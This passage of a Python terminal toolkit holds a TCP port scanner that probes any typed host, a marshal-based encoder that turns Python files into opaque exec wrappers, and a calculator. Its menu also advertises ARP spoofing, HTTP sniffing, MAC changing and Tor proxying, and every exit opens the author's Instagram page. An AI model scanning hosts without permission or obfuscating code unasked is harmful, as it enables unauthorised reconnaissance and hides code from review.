	                        print("\t"+client["ip"] + "\t\t" + client["mac"])
	
	
	                try:
	                  scan_result = scan(ip, int)
	                  result(scan_result)
	                  if public_ip:
	                      print("\n\t      You're IP addr :", public_ip+"\n\n")
	                      time.sleep(4)
	                      continue
	                except :
	                       time.sleep(1)
	                       print("\n\n\n    \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mError From IP addr Or INTERFACE\033[0m\033[31m\033[1m * !!\033[0m\033[1m\n\n")
	                       time.sleep(1)
	                       continue

	except KeyboardInterrupt  :
	
	
	     while True:
	            try :
	
	              os.system("clear")
	              os.system("\tfiglet Good Bey | lolcat -p 6")
	              Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	              Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	              Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	              time.sleep(0.5)
	              os.system("xdg-open Https://instagram.com/users/mrRobot")
	              exit("\n\n\n")
	            except (KeyboardInterrupt,TypeError):
	                  continue






def enc():
	
	try:
	 os.system("clear")
	 def times():
	   time = datetime.datetime.now()
	   print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit"))
	 times()
	 def banner():
	   print("""\t""",Colors.green,"""
                           ,A
                          g@@
      A.                 d@V@
      i@b               iA` @                    .A
      i@V@s            dA`  @                   ,@@i
      i@ '*@Ws______mW@f    @@                  ]@@@
       @]  '^********f`     @@@                g@!l@
       @b           .  ,g   @@@W             ,W@[ l@
       ]@   Mmmmmf  ~**f^   @@^@@Wm_.      _g@@`  l@
        M[    ^^      ^^    @@  ^*@@@@@@@@@@@f`   l@
        ]@i  '[]`  . '[]`   @@      ~~~~~~~`      l@
        '@W       |[        @@               _.   l@
         Y@i      'Ns    .  @@   _m@@m,    g*~VWi l@
          M@. ,.       g@` ]@@  gP    V,  '  m- ` l@
          '@W  Vmmmmmm@f   @@@. ~  m-    g   '    l@
           '@b  'V***f    g@A@W    '     @        l@
            '*W_         g@A`M@b       g M_.      l@
              'VMms___gW@@f   @@.      '- ~`      W@
                 ~*****f~`     @@.     ,_m@Ws__   @@
                               '@@.   gA~`   ~~* ]@P
                                 M@s.'`         g@A
                                  V@@Ws.    __m@@A
                                    ~*M@@@@@@@@*`
	   \033[1m\033[34m""")
	 banner()
		
	
	 print(Box.DoubleCube("[+] encoding file "))
	 Write.Print ("\n  [-] q Or ^C To exit \n",Colors.purple_to_red, )
	 Write.Print ("""\n  [-] Type out To Back Menu  \n\n""",Colors.green_to_cyan,)
	
	
	 while True:
	   while True:
	     my_file = Write.Input("\n\n\t{ ! } Choose File To Encrypt :  ",Colors.blue_to_green,)
	     if my_file.lower() in ["out","home","back"]:
	            home()
	
	     elif my_file.lower() in ["q","x","quit","exit"]:
	
	
	            while True:
	                        try :
	
	                          os.system("clear")
	                          os.system("\tfiglet Good Bey | lolcat -p 6")
	                          Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                          Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                          Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                          time.sleep(0.5)
	                          os.system("xdg-open Https://instagram.com/users/mrRobot")
	                          exit("\n\n\n")
	                        except (KeyboardInterrupt,TypeError):
	                           continue
	
	
	
	
	
	
	
	
	
	     if os.path.isfile(my_file):
                   if ".py" in my_file: pass
                        
                   else :
                        print("\n\n\t \t \033[31m[\033[0m!\033[1m\033[31m] \033[4m\033[31m \033[3m* Please Select Just File Python (.py) *\033[0m")
                        continue
	     if not os.path.isfile(my_file):
	         print("\n\n\t \t \033[31m[\033[0m!\033[1m\033[31m] \033[4m\033[31m \033[3m* Oops File not exists , Try again*\033[0m")
	         continue
	
	     f = open(my_file, "r") 
	     code1 = f.read()
	     f.close()
	     code = compile(code1, "", "exec")
	     bytecode = marshal.dumps(code)
	
	     new_file = os.path.join(os.path.dirname(__file__), "New_" + os.path.basename(my_file))
	     with open(new_file, "wb") as f:
	       f.write(("import marshal\n" + "exec(marshal.loads(" + repr(bytecode) + "))").encode())
	
	
	     print ("\n\n\n\n\t\t   \033[3m\033[1m\033[36m\033[4m*** Encoding In Progress\033[0m ...\n\n\n\n")
	     with tqdm (total=100) as pbar:
	      for i in range (100):
	          time.sleep(0.08)
	          pbar.update(1)
	     print("\033[1m\033[33m\n\n\n\t")
	     print(Box.DoubleCube("[^ _ ^] Finish converting you're file "))
	     print("\033[0m")
	     Write.Print("\t[ ? ] Do you want to encrypt another file ? : (y/n) \n",Colors.orange,)
	     while True:
	      au = input("""\n\n\033[1m{?} Type \033[32m> ..  \033[0m """)
	      if au =="y" : break 
	      elif au.lower() == "out":
	           home()
	      elif au in ["quit","exit","q","x"]:
	            while True:
	                        try :
	
	                          os.system("clear")
	                          os.system("\tfiglet Good Bey | lolcat -p 6")
	                          Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool ",Colors.cyan_to_green,)
	                          Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                          Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                          time.sleep(0.5)
	                          os.system("xdg-open Https://instagram.com/users/mrRobot")
	                          exit("\n\n\n")
	                        except (KeyboardInterrupt,TypeError):
	                           continue
	
	
	
	
	
	
	
	
	
	
	
	
	
	      elif au == "n" :
	           while True:
	                        try :
	
	                          os.system("clear")
	                          os.system("\tfiglet Good Bey | lolcat -p 6")
	                          Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool ",Colors.cyan_to_green,)
	                          Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                          Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                          time.sleep(0.5)
	                          os.system("xdg-open Https://instagram.com/users/mrRobot")
	                          exit("\n\n\n")
	                        except (KeyboardInterrupt,TypeError):
	                           continue
	
	
	

	
	      else :
	        print("\n\n \t \033[31m[\033[0m!\033[1m\033[31m] \033[4m\033[31m \033[3m* Oops You Didn't Answer Correctly *\033[0m")
	      continue
	
	
	except KeyboardInterrupt:
	
	
	
	
	
	         while True:
	                        try :
	
	                          os.system("clear")
	                          os.system("\tfiglet Good Bey | lolcat -p 6")
	                          Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                          Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                          Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                          time.sleep(0.5)
	                          os.system("xdg-open Https://instagram.com/users/mrRobot")
	                          exit("\n\n\n")
	                        except (KeyboardInterrupt,TypeError):
	                           continue 





def cal():
	try:
	 
	 os.system("clear")
	 def times():
	   time = datetime.datetime.now()
	   print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit\n"))
	 times()
	 def banner():
	   print("""\t\033[1m\033[32m 
\t       +---------------------------+
\t       | ///////////////////////// |
\t       +---------------------------+
\t       | [              1,264.45 ] |
\t       +---------------------------+
\t       |                           |
\t       |                           |
\t       | [sto] [rcl] [<--] [AC/ON] |
\t       |                           |
\t       | [ ( ] [ ) ] [sqr] [  /  ] |
\t       |                           |
\t       | [ 7 ] [ 8 ] [ 9 ] [  *  ] |
\t       |                           |
\t       | [ 4 ] [ 5 ] [ 6 ] [  -  ] |
\t       |                           |
\t       | [ 1 ] [ 2 ] [ 3 ] [  +  ] |
\t       |                           |
\t       | [ 0 ] [ . ] [+/-] [  =  ] |
\t       |                           |
\t       +---------------------------+
	    \033[33m""")
	 banner()
	 print(Colors.yellow)
	
	 print(Box.DoubleCube("[+] Mathematics"))
	 Write.Print ("  [-] Type out To Back Menu \n",Colors.purple_to_red, )
	 Write.Print ('\n  [-] q or ^C To Exit \n\n',Colors.green_to_yellow,)
	 # BANNER
	
	 # choose numbers
	
	 while True:
	
	    while True:
	     try:
	
	        number1= Write.Input("\n\n [+]  Choose a number > .. ",Colors.green_to_blue,)
	        if number1.lower() in ["out","home","back"]:
	           home()
	
	        elif number1.lower() in ["q","quit","exit","x"]:
	
	              while True:
	                try : 
	
	                  os.system("clear")
	                  os.system("\tfiglet Good Bey | lolcat -p 6")
	                  Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                  Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                  Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                  time.sleep(0.5)
	                  os.system("xdg-open Https://instagram.com/users/mrRobot")
	                  exit("\n\n\n")
	                except (KeyboardInterrupt,TypeError):
	                   continue
	
	
	
	
	
	
	
	
	
	
	        number1=float(number1)
	        break
	     except ValueError:
	
	        print("\n\n \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Please Write Just numbers \033[0m\033[31m\033[1m * !!!\n")
	        continue
	
	
	    while True:
	       operation = Write.Input("\n\t[!] type math code  "+"Ex .. :  / + * -   : ",Colors.gray,)
	       if operation.lower()in ["out","home","back"]:
	           home()
	       elif operation  == "/" : break
	       elif operation == "+" : break
	       elif operation == "-" : break
	       elif operation == "*" : break
	       elif operation.lower() in ["quit","exit","q"]:
	
	
	          while True:
	                try :
	
	                  os.system("clear")
	                  os.system("\tfiglet Good Bey | lolcat -p 6")
	                  Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                  Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                  Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                  time.sleep(0.5)
	                  os.system("xdg-open Https://instagram.com/users/mrRobot")
	                  exit("\n\n\n")
	                except (KeyboardInterrupt,TypeError):
	                   continue
	
	
	
	
	
	
	
	
	
	       else:
	           print("\n\n\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Oops you didn't answer correctly \033[0m\033[31m\033[1m * !!!\n")
	           continue
	    while True:
	      try:
	        number2= Write.Input("\n [+] Choose a number 2 > .. ",Colors.green_to_blue,)
	        if number2.lower() in ["out","home","back"]:
	           home()
	
	        elif number2.lower() in ["q","exit","quit","x"]:
	
	           while True:
	                try :
	
	                  os.system("clear")
	                  os.system("\tfiglet Good Bey | lolcat -p 6")
	                  Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                  Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                  Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                  time.sleep(0.5)
	                  os.system("xdg-open Https://instagram.com/users/mrRobot")
	                  exit("\n\n\n")
	                except (KeyboardInterrupt,TypeError):
	                   continue
	
	
	        number2=float(number2)
	        break
	      except ValueError:
	           print("\n\n \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Please Write Just numbers \033[0m\033[31m\033[1m * !!!\n")
	           continue
	    try:
	       if operation == "/":
	          d = number1/number2
	          Write.Print("\n\n\t[^_^] The result is : ",Colors.blue_to_purple,)
	          print(d ,"\n\n")
	    except (ZeroDivisionError):
	        print("\n\n\t\033[1m\033[31mError !!")
	    if operation == "+":
	          d = number1+number2
	          Write.Print("\n\n\t[^_^] The result is : ",Colors.blue_to_purple,)
	          print(d ,"\n\n")
	
	    elif operation == "-":
	         d = number1-number2
	         Write.Print("\n\n\t[^_^] The result is : ",Colors.blue_to_purple,)
	         print(d ,"\n\n")
	
	    elif operation == "*":
	         d = number1*number2
	         Write.Print("\n\n\t[^_^] The result is : ",Colors.blue_to_purple,)
	         print(d ,"\n\n")
	
	
	except (KeyboardInterrupt,TypeError):
	
	
	
	     while True:
	                try :
	
	                  os.system("clear")
	                  os.system("\tfiglet Good Bey | lolcat -p 6")
	                  Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                  Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                  Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                  time.sleep(0.5)
	                  os.system("xdg-open Https://instagram.com/users/mrRobot")
	                  exit("\n\n\n")
	                except (KeyboardInterrupt,TypeError):
	                   continue













def scpo():
	os.system("clear")
	
	try:
	 def times():
	   time = datetime.datetime.now()
	   print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit\n"))
	 times()
	 def banner():
	   print("""\t""",Colors.orange,"""
		     /\______  __
		    /-~     ,^~ / __n
		   / ,---x /_.-"L/__,\.
		  /-".---.\_.-'/!"  \ \.
		  0\/0___/   x' /    ) |
		  \.______.-'_.{__.-"_.^
		   `x____,.-",-~( .-"
		      _.-| ,^.-~ "\.
		 __.-~_,-|/\/     `i
		/ u.-~ .-{\/     .-^--.
		\/   v~ ,-^x.____}--r |
		    / /"            | |
		  _/_/              !_l_
		o~_//)             (_\\_~o
		~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
	    \033[1m\033[31m""")
	 banner()
	 print("\033[35m")
	 print(Box.DoubleCube("* Port Scan"))
	 Write.Print ("\n  [-] ^C or q to Exit \n",Colors.purple_to_red, )
	 Write.Print ("""\n  [-] Type out To Back Menu \n\n""",Colors.cyan_to_green,)
	
	
	
	
	
	 print("\n\t\t\033[35m===> write URL or IP to scan\n \n\t\t    \033[31m\033[4mEx\033[0m  \033[1m\033[31m(\033[1m\033[36m\033[3mURL : www.google.com\033[31m)\033[31m\n\t\t          (\033[1m\033[36m\033[3mIP : 192.168.1.1\033[31m)\033[0m")
	
	
	 #======= Scanning =====>
	
	 while True :
	
	
	  while True :
	   host = Write.Input("\n\n\n [ + ] write IP adreess or URL > .. ",Colors.yellow_to_green,)
	   if host.lower() in ["out","back","home"] :
               
                home()
	   elif len(host.strip()) == 0:
	     print("\n\n\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4mHost Is Empty\033[0m\033[31m\033[1m * !!")
	     continue
	   elif host.lower() in ["q","exit"]:
	      while True:
	        try :
	
	          os.system("clear")
	          os.system("\tfiglet Good Bey | lolcat -p 6")
	          Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	          Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	          Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	          time.sleep(0.5)
	          os.system("xdg-open Https://instagram.com/users/mrRobot")
	          exit("\n\n\n")
	        except (KeyboardInterrupt,TypeError):
	           continue
	
	
	
	   else:
	      break
	
	  print("\033[31m\033[1m\n\n\n\t* 1) Scan all ports 1-65000 ")
	  print("\033[31m\033[1m\n\t* 2) Choose number port to scan ")
	  while True:
	   ask = Write.Input("\n\n   [+] answer > : ",Colors.orange,)
	   if ask in ["2","1"]:
	     break

	   elif ask.lower() in ["out","home","back"] :
                   home()
	   elif ask.lower() in ["q","exit"]:
	    while True:
	     try :
	
	             os.system("clear")
	             os.system("\tfiglet Good Bey | lolcat -p 6")
	             Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	             Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	             Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	             time.sleep(0.5)
	             os.system("xdg-open Https://instagram.com/users/mrRobot")
	             exit("\n\n\n")
	     except (KeyboardInterrupt,TypeError):
	          continue
	
	
	
	   else :
	       print("\n\n \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Oops you didn't answer correctly \033[0m\033[31m\033[1m * !!!")
	       continue
	
	
	  def is_port_open(host, port):
	    try :
	         s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	         s.settimeout(0.4)
	         s.connect((host, port))
	         s.close()
	         return True
	
	    except (socket.timeout, ConnectionRefusedError, OSError):
	         return False
	
	  def all():
	    def is_port_open(host, portl):
	       try:
	            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	            s.settimeout(0.4)
	            s.connect((host, portl))
	            s.close()
	            return True
	       except (socket.timeout, ConnectionRefusedError, OSError):
	
	            return False
	    open_ports = []
	    print("\n\n")
	    for portl in tqdm(range(1, 65000)):
	        if is_port_open(host, portl):
	            open_ports.append(portl)
	    if open_ports:
	          print("\n")
	          print("\n\t\033[1m\033[36m[^ _ ^]\033[35m The following ports are open: \033[37m", open_ports)
	    else:
	          print("\n")
	          print("""\n\t\033[1m\033[31m       (- _ -)\033[35m No open ports found . """)
	
	
	
	
	
	  if ask == "1":
	    all()
	  elif ask == "2":
	     while True:
	       try:
	         port = Write.Input("\n\t[?] write number port > .. ",Colors.yellow,)

	         if port.lower() in ["home","back","out"] :
                      home()
	         elif port.lower() in ["q","exit","quit","x"]:
	             while True:
	                  try :
	
	                    os.system("clear")
	                    os.system("\tfiglet Good Bey | lolcat -p 6")
	                    Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	                    Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                    Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                    time.sleep(0.5)
	                    os.system("xdg-open Https://instagram.com/users/mrRobot")
	                    exit("\n\n\n")
	                  except (KeyboardInterrupt,TypeError):
	                     continue
	         port = int(port)
	
	         if is_port_open(host, port):
	             print("\n\n\n")
	             print("\t\033[1m\033[36m        [^ _ ^]\033[35m The Port \033[37m",port ,"\033[35m Is Opend ")
	         else :
	            print("\n\n")
	            print ("""\t\033[1m\033[31m        (- _ -)\033[35m The Port \033[37m""",port ,"\033[35m Is Closed ")
	         break
	
	       except ValueError:
	
	          print("\n\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Write Just Numbers\033[0m\033[31m\033[1m * !!\n")
	          continue
	
	except (TypeError,KeyboardInterrupt):
	
	
	      while True:
	       try :
	         os.system("clear")
	         os.system("\tfiglet Good Bey | lolcat -p 6")
	         Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
	         Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	         Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	         time.sleep(0.5)
	         os.system("xdg-open Https://instagram.com/users/mrRobot")
	         exit("\n\n\n")
	       except (KeyboardInterrupt,TypeError):
	          continue
	


def home():
	os.system("clear")
	def times():
	   time = datetime.datetime.now()
	   print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t     type ^C to exit\n"))
	times()
	def banner():
	  print("""\033[1m\033[32m                 ,----------------,              ,---------,
	    ,-----------------------,          ,"        ,"|
	  ,"                      ,"|        ,"        ,"  |
	 +-----------------------+  |      ,"        ,"    |
	 |  .-----------------.  |  |     +---------+      |
         |  |                 |  |  |     | -==----'|      |
	 |  |  I LOVE DOS!    |  |  |     |         |      |
	 |  |  Bad command or |  |  |/----|`---=    |      |
	 |  |  C:\>_          |  |  |   ,/|==== ooo |      ;
	 |  |                 |  |  |  // |(((( [33]|    ,"
	 |  `-----------------'  |," .;'| |((((     |  ,"
	 +-----------------------+  ;;  | |         |,"
	    /_)______________(_/  //'   | +---------+
       ___________________________/___  `,
      /  oooooooooooooooo  .o.  oooo /,   \,"-----------
     / ==ooooooooooooooo==.o.  ooo= //   ,`\--{)B     ,"
    /_==__==========__==_ooo__ooo=_/'   /___________,"
    `-----------------------------' \033[0m""")
	banner()
	
	print(Colors.red,"""
    \t            __  __ _____ _   _ _   _
    \t           |  \/  | ____| \ | | | | |
    \t           | |\/| |  _| |  \| | | | |
    \t           | |  | | |___| |\  | |_| |
    \t           |_|  |_|_____|_| \_|\___/""")	
	def menu():
	 print("""\033[0m
     _______________________________________________________
    |           |                                           |
    |   \033[1m\033[34m\033[4mNumber\033[0m  |\033[1m \033[34m             \033[4mO P T I O N S\033[0m                |
    |___________|___________________________________________|
    |           |                                           |
    |  \033[1m\033[31m {\033[36m 1\033[31m }\033[0m   | \033[1m\033[32m [+] \033[1m\033[35m \033[3mScan Network \033[0m                       |
    |           |                                           |
    |   \033[1m\033[31m{\033[36m 2\033[31m }\033[0m   | \033[1m\033[32m [+] \033[1m\033[35m \033[3mScan Port In device & WebSite       \033[0m|
    |           |                                           |
    |  \033[1m\033[31m {\033[36m 3\033[31m }\033[0m   |\033[1m\033[32m  [+] \033[1m \033[35m\033[3mArp Spoofing\033[0m                        |
    |           |                                           |
    |  \033[1m\033[31m { \033[36m4\033[31m }\033[0m   |\033[1m \033[32m [+]\033[1m \033[35m \033[3mSniff http packet\033[0m                   |
    |           |                                           |
    |  \033[1m\033[31m { \033[36m5\033[31m }\033[0m   |\033[1m \033[32m [+]\033[1m \033[35m \033[3mChange MAC addr\033[0m                     |
    |           |                                           |
    |  \033[1m\033[31m { \033[36m6\033[31m }\033[0m   |\033[1m \033[32m [+]\033[1m \033[35m \033[3mEncode File Python\033[0m      	    |
    |           |                                           |
    |  \033[1m\033[31m { \033[36m7\033[31m }\033[0m   |\033[1m \033[32m [+]\033[1m \033[35m \033[3mproxychains with tor\033[0m                |
    |           |                                           |
    |  \033[1m\033[31m { \033[36m8\033[31m }\033[0m   |\033[1m \033[32m [+]\033[1m \033[35m \033[3mCalculator\033[0m      	            |
    |___________|___________________________________________|

	    """)
	menu()
	
	
	while True :
	  try :
	    choose = Write.Input("\n\t      [^ _ ^] Choose >  ",Colors.green_to_cyan,)
	
	    if choose.lower() in ["q","quit","exit","x"]:


                      os.system("clear")
                      os.system("\tfiglet Good Bey | lolcat -p 6")
                      Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool ",Colors.cyan_to_green,)
                      Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
                      Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
                      time.sleep(0.5)
                      os.system("xdg-open Https://instagram.com/users/mrRobot")
                      exit("\n\n\n")





	    choose = int(choose)
	    if choose in [4,3,2,1,5,6,7,8] :
	      break
	    else :
	         print("\n\n\t \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Oops you didn't answer correctly \033[0m\033[31m\033[1m * !!\n")
	         continue
	  except(ValueError) :
	        print("\n\n\t \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4m Oops you didn't answer correctly \033[0m\033[31m\033[1m * !!\n")
	  except (KeyboardInterrupt,TypeError):
	   while True:
	    try :
	
	      os.system("clear")
	      os.system("\tfiglet Good Bey | lolcat -p 6")
	      Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool ",Colors.cyan_to_green,)
	      Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	      Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	      time.sleep(0.5)
	      os.system("xdg-open Https://instagram.com/users/mrRobot")
	      exit("\n\n\n")
	    except (KeyboardInterrupt,TypeError):
	          continue











	if choose == 2:
             time.sleep(0.6)
             scpo()
	elif choose == 4:
             time.sleep(0.6)
             snpa()


	elif choose == 3:
            time.sleep(0.6)
            arspo()
	elif choose == 1 :
            time.sleep(0.6)
            scn()

	elif choose == 6 :

          time.sleep(0.6)
          enc()

	elif choose == 5 :
          time.sleep(0.6)
          chmac()
	elif choose == 8 :
          time.sleep(0.6)
          cal()
	elif choose == 7 :
          time.sleep(0.6)
          change_ip()
home()








